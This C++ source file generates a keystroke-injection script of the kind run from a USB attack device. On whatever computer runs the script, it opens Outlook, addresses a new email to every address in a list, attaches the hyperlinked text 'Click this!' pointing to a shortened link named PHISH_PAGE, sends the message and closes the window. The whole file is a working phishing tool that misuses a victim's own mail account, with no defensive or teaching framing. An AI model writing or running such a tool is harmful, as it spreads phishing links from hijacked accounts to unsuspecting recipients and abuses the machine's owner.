#include <iostream>
#include <fstream>
#include <string>
#include <vector>

const std::string PHISH_PAGE = "http://bit.ly/3Djik3R";

int main(){
    std::ifstream email_file("email_list.txt");
    std::ofstream script("email_list_script.txt");
    std::vector<std::string> emails;

    std::string line;
    while(std::getline(email_file, line)){
        emails.push_back(line);
    }

    script << "CTRL ESC\n"
              "DELAY 1000\n"
              "STRING outlook\n"
              "DELAY 1000\n"
              "ENTER\n"
              "DELAY 6000\n"
              "CTRL n\n"
              "DELAY 1000\n";

    // The long delay helps to account for contact lookup times
    for(int i = 0; i < emails.size(); i++){
        script << "STRING " << emails[i] 
               << "\nDELAY 500\nSTRING ;\nDELAY 500\n";
    }

    script << "DELAY 500\n"
              "TAB\n"
              "STRING Automated Script Test\n"
              "TAB\n"
              "STRING I sure hope this worked.\n"
              "ENTER\n"
              "STRING Click this! \n"
              "DELAY 500\n"
              "CTRL K\n"
              "DELAY 3000\n"
              "STRING ";

    script << PHISH_PAGE << " \nDELAY 500\nENTER\nDELAY 500\n"
                            "CTRL ENTER\nDELAY 1000\nENTER\n"
                            "DELAY 500\nALT F4\n";

               

    email_file.close();
    script.close();
    return 0;
}
